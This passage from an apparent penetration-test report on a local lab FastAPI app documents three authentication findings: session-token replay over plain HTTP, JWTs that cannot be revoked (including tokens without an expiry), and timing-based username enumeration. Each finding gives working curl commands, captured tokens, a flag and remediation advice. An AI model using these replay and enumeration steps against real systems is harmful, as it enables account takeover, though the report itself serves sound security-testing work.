  -X POST http://host.docker.internal:18081/edit_profile/2 \
  --data-urlencode 'name=company2' --data-urlencode 'level=true'
```

**Step 5: Prove no server-side revocation stops the replay**

Step 4 — Prove the stolen token cannot be revoked by the victim: replay the same captured token again after the victim has discarded it locally (no logout endpoint exists in main.py, and there is no server-side denylist). Every replay returns HTTP 200 for the full 30-minute TTL.

```bash
curl -sS -o /dev/null -w 'HTTP %{http_code}' \
  -b 'access_token=Bearer <CAPTURED_TOKEN>' \
  http://host.docker.internal:18081/company/2/jobs
# Observed: HTTP 200 (replayed indefinitely until exp)
```

**Proof of Impact:**

```http
1. Session token captured in cleartext from the login exchange (no TLS, no Secure flag, no HSTS):
HTTP/1.1 303 See Other
server: uvicorn
location: /company/2/jobs
set-cookie: access_token="Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIyIiwiZXhwIjoxNzk3MjEzOTEyfQ.v0z5SMdyhkJx7wANF9VFEYcoiOaKMxFYQPy-p-rfPd8"; HttpOnly; Path=/; SameSite=lax
```

```html
2. Attacker replays the stolen token and reads the victim's protected data as the victim — HTTP 200, victim's jobs page rendered:
<h2>Jobs for Company 2</h2>
<li class="list-group-item"><p>company2 Job 1:company2 Job 1 Description</p></li>
<li class="list-group-item"><p>company2 Premium Listing:flag{c131ab68-2257-46c7-bf43-a1df6742f4f7}</p></li>
```

3. Attacker writes to the victim's account as the victim — POST /edit_profile/2 with the stolen cookie renamed the victim's company record (HTTP 200, 'Profile updated successfully'); the original record (name=company2, level=true) was restored immediately afterwards. 4. No revocation: the same token was replayed again after the victim had discarded it locally — still HTTP 200; no logout/revocation/denylist code exists anywhere in main.py, so the stolen token remains valid for its full 30-minute TTL. 5. Header absence confirmed live.

**Remediation:**
Serve the application over TLS and set secure=True on the session cookie at main.py:104; add the Strict-Transport-Security header (e.g., max-age=31536000; includeSubDomains) via middleware and Cache-Control: no-store on POST /token responses; additionally add a logout endpoint with a server-side token denylist so captured tokens can be revoked before expiry.

**Notes:**

Contributing factors observed in source: main.py:104 issues the cookie with httponly=True only (no secure=True); main.py:19-20 constructs app = FastAPI() with no security middleware; there is no logout endpoint and no token denylist, so a captured token cannot be revoked server-side. HttpOnly and SameSite=lax mitigate XSS-based token theft but do nothing against passive network observation — the attack demonstrated here. Header absence confirmed live: GET / returns no Strict-Transport-Security and no Cache-Control; the login POST /token (303) and failed-login response (200) carry no Cache-Control: no-store.

### AUTH-07: No Revocation Mechanism for Stateless JWT Access Tokens

**Summary:**
- **Severity:** Low
- **OWASP:** A07:2025 — Authentication Failures
- **Vulnerable location:** POST /token (main.py:93-105); token verification at GET /company/{company_id}/jobs and GET/POST /edit_profile/{company_id} (main.py:127-133, 162-168, 181-188)
- **Auth state:** Attacker holds a captured session cookie (obtained e.g. by network observation over plain HTTP); no application credentials of the attacker's own beyond the captured token
- **Status:** Exploited
- **Prerequisites:** Attacker must obtain the victim's access_token cookie value (e.g., by network observation over the application's plain-HTTP transport, or by use of a shared/unattended workstation where the login session persists). The victim account must exist with its seeded credentials, which are re-seeded on every container startup (main.py:57-90 wipes all data at boot), so exploitation must occur while the target container is running.

**Overview:**
Authentication is a purely stateless HS256 JWT delivered as an HttpOnly cookie with no server-side session record. The captured session cookie was replayed verbatim from an external attacker machine and returned 200 with the victim's protected job listings and profile. No revocation mechanism exists anywhere in the codebase (no logout route, no denylist, no password-change invalidation), so the token remained valid after all attacker and user actions short of its 30-minute exp. Additionally, tokens minted without an exp claim are accepted forever, so the TTL bound itself has a bypass path for any token captured that lacks the claim.

**Impact:**
Account takeover of the victim tenant's session from an external attacker machine: the stolen access_token cookie authenticated read access to the victim's protected job listings (GET /company/1/jobs → 200 with victim content vs 401 control) and write access to the victim's profile (POST /edit_profile/1 → 200 'Profile updated successfully'). No revocation lever exists: no logout/revoke route (all probed routes 404), no server-side invalidation on profile change (token still 200 afterward), so the token stays valid for its full lifetime. Tokens lacking an exp claim are valid forever (live-verified: no-exp token → 200), making the TTL mitigation incomplete.

**Exploitation Steps:**

**Step 1: Capture the session credential from POST /token**

Step 1 — Capture the session credential. Log in to the target as the victim user over the public interface and capture the Set-Cookie header issued by POST /token. Store the cookie value (including the literal double-quote characters the application wraps around it) as $TOKEN.

```bash
curl -i -X POST http://host.docker.internal:18081/token -d "username=$username&password=$password" -o login_resp.txt
grep -i '^set-cookie' login_resp.txt
# Observed: HTTP/1.1 303 See Other; location: /company/1/jobs; set-cookie: access_token="Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxIiwiZXhwIjoxNzk3MjEzNzA0fQ.zHAlxzL-7EtINhillzAkXacPXYsYJX-PqISa_Xd1DM8"; HttpOnly; Path=/; SameSite=lax
```

**Step 2: Replay the captured token against a protected endpoint**

Step 2 — Replay the captured token from the attacker's own machine against a protected endpoint to impersonate the victim. Control check without the cookie returns 401, confirming the response difference is caused solely by the replayed credential.

```bash
curl -i -H "Cookie: access_token=$TOKEN" http://host.docker.internal:18081/company/1/jobs
# Observed: HTTP 200 with the victim's job listings ('demo Job 1 Description')
curl -s -o /dev/null -w '%{http_code}' http://host.docker.internal:18081/company/1/jobs   # 401
```

**Step 3: Demonstrate write-side impersonation with the stolen token**

Step 3 — Demonstrate write-side impersonation: the same captured token authenticates a state-changing POST on the victim's profile (submitted with the victim's original values, so shared target state is not mutated).

```bash
curl -s -o post_resp.html -w '%{http_code}' -X POST -H "Cookie: access_token=$TOKEN" -d 'name=demo&level=0' http://host.docker.internal:18081/edit_profile/1
# Observed: HTTP 200 with 'Profile updated successfully'
```

**Step 4: Prove no revocation path exists**

Step 4 — Prove no revocation exists. (a) No logout/revoke route exists anywhere in main.py or crud.py (verified by grep and by probing candidate routes, all returning 404). (b) After the attacker replayed the token and even after a server-side action (the profile write in Step 3), the token still works — there is nothing the user or server can do to kill it before its 30-minute exp.

```bash
curl -s -o /dev/null -w '%{http_code}' -H "Cookie: access_token=$TOKEN" http://host.docker.internal:18081/company/1/jobs   # still 200
curl -s -o /dev/null -w '%{http_code}' -X POST -H "Cookie: access_token=$TOKEN" http://host.docker.internal:18081/logout   # 404
```

**Step 5: Confirm the exp claim is enforced**

Step 5 — Confirm the 30-minute TTL is genuinely enforced (the one bound that does hold) by minting a correctly signed token whose exp claim is in the past and replaying it. Observed: 401 — the exp claim is validated server-side.

```bash
curl -s -o /dev/null -w '%{http_code}' -H "Cookie: access_token=\"Bearer $EXPIRED_JWT\"" http://host.docker.internal:18081/company/1/jobs
# Observed: 401
```

**Step 6: Replay a validly signed token with no exp claim (accepted forever)**

Step 6 — Exploit the gap in the TTL bound itself: mint a validly signed token for the same sub with NO exp claim and replay it. The server accepts it indefinitely. Any session credential of this shape (validly signed, no exp) is a permanent, irrevocable credential — the TTL mitigation only covers tokens that carry the claim.

```bash
curl -s -o noexp_resp.html -w '%{http_code}' -H "Cookie: access_token=\"Bearer $NOEXP_JWT\"" http://host.docker.internal:18081/company/1/jobs
# Observed: 200 with the victim's listings
```

**Proof of Impact:**

1. Stolen-cookie replay succeeds from an external attacker machine — the attacker now holds and acts with the victim's authenticated session. Capture (victim login over the public interface): POST /token with username/password returns HTTP/1.1 303 See Other, location /company/1/jobs, set-cookie access_token="Bearer <JWT>"; HttpOnly; Path=/; SameSite=lax. Replay: curl -H 'Cookie: access_token="Bearer <captured-jwt>"' http://host.docker.internal:18081/company/1/jobs returns 200 with the victim's protected job listings ('demo Job 1 Description'); the same request without the cookie returns 401.

```bash
2. Write-side impersonation with the stolen token:
curl -X POST -H 'Cookie: access_token="Bearer <captured-jwt>"' -d 'name=demo&level=0' http://host.docker.internal:18081/edit_profile/1
# -> HTTP 200, body contains 'Profile updated successfully'
```

```bash
3. No revocation path exists. Candidate logout/revoke routes all return 404, and the captured token continued to return 200 after the profile-write action:
curl -X POST -H "Cookie: access_token=$TOKEN" http://host.docker.internal:18081/logout      # 404
# POST /api/logout -> 404 | POST /auth/logout -> 404 | POST /token/logout -> 404 | POST /revoke -> 404
curl -H "Cookie: access_token=$TOKEN" http://host.docker.internal:18081/company/1/jobs      # 200 (still valid)
Source confirms: grep of main.py/crud.py/models.py finds no 'logout', 'revoke', 'denylist', or 'blacklist' anywhere.
```

4. The exp claim is enforced (the one working bound): a correctly signed token with an expired exp returned 401. 5. The exp-less token gap: a validly signed token with no exp claim returned 200 indefinitely — any such credential is permanent and irrevocable.

**Remediation:**
Add server-side session state for access tokens: persist a token identifier (jti) with an expiry in a server-side store (e.g., SQLite table or Redis) checked on every authenticated request, add a logout/revocation route that deletes the entry, and reject any token lacking an exp claim at verification time (require exp in the decoded payload or default it when absent).

**Notes:**

Mitigating controls that held under testing: (1) the exp claim is server-enforced — expired replay got 401; (2) tenant scoping is enforced — cross-tenant replay got 401; (3) cookie is HttpOnly + SameSite=lax, so JavaScript/XSS theft is not the capture path; the practical capture path is network observation over plain HTTP (no Secure flag, no HSTS). The unrevocable-token defect is the residual risk: once captured, 30 minutes (or forever for exp-less tokens) of full victim-session impersonation with no revocation lever. A related robustness defect documented by the analysis phase (not a credential bypass): a malformed cookie without a 'Bearer ' prefix triggers an unhandled IndexError → HTTP 500 (verified live).

### AUTH-08: Username Enumeration on POST /token via bcrypt Response-Timing Differential

**Summary:**
- **Severity:** Low
- **OWASP:** A07:2025 — Authentication Failures
- **Vulnerable location:** POST /token (authenticate_company, main.py:50-56)
- **Auth state:** Unauthenticated
- **Status:** Exploited
- **Prerequisites:** Network access to http://host.docker.internal:18081 only; no credentials or authentication required for the enumeration itself.

**Overview:**
authenticate_company returns False immediately for unknown usernames before running bcrypt verify_password, so response latency on POST /token is an account-existence oracle (~170 ms for existing usernames vs ~1-5 ms for unknown ones, ~31-200x gap with zero overlap between classes). The oracle was weaponized to enumerate the live account list and chained into a successful login as an enumerated account, gaining access to that account's protected job listings.

**Impact:**
An unauthenticated remote attacker can reliably enumerate which company account names are valid on POST /token (~31-200x latency separation with zero overlap between classes), then direct unthrottled brute-force/credential-stuffing at only the confirmed-existing accounts. Demonstrated end-to-end: enumerated ['demo', 'company2'] as the valid account list, then logged in as the discovered account and accessed its protected job listings (200) with the resulting session cookie.

**Exploitation Steps:**

**Step 1: Enumerate valid account names via the timing oracle**

Enumerate valid account names via the timing oracle. Send repeated POST requests to the login endpoint with a fixed wrong password and measure per-username latency; usernames whose mean latency exceeds a threshold (~50 ms; observed ~170 ms) exist because bcrypt verify runs, while ~1-5 ms responses short-circuit as non-existent. The response body is identical ('Incorrect username or password') in both cases, so only timing leaks.

```bash
for u in demo company1 company2 company3 company4 admin root test; do
  curl -s -o /dev/null -w "$u %{time_total}" -X POST -d "username=$u&password=definitely_wrong_pw_123" http://host.docker.internal:18081/token
done
# Observed: demo=170.09ms EXISTING, company2=169.39ms EXISTING, all others <=1.06ms NONEXISTENT
```

**Step 2: Chain the enumeration into a targeted login on a confirmed-existing account**

Chain the enumeration into a targeted credential attack: for each enumerated existing account, attempt logins with candidate passwords (weak/default/stuffed lists). POST /token has no rate limiting or lockout, so guessing is unthrottled. Using the app's published default credential for the enumerated account:

```bash
curl -i -X POST -d 'username=$username&password=$password' http://host.docker.internal:18081/token
# Observed: HTTP 303 redirect to /company/1/jobs with Set-Cookie: access_token=Bearer <JWT>; HttpOnly; Path=/; SameSite=lax
```

**Proof of Impact:**

Demonstrated end-to-end: the timing oracle enumerated ['demo', 'company2'] as the valid account list (demo=170.09ms EXISTING, company2=169.39ms EXISTING, all other probed usernames <=1.06ms NONEXISTENT), then the attacker logged in as the discovered account and accessed its protected job listings (HTTP 200) with the resulting session cookie.

**Remediation:**
Make the non-existent-user path take the same time as the existing-user path: run a dummy bcrypt verification (passlib's verify against a fixed hash) when the username is not found before returning False, so both paths cost the bcrypt work; optionally return a generic combined error and add rate limiting on POST /token to slow enumeration.

**Notes:**

The response body is identical in both cases ('Incorrect username or password'), so only response timing leaks account existence; the oracle was weaponized live to enumerate the account list and chain into a successful authenticated session.
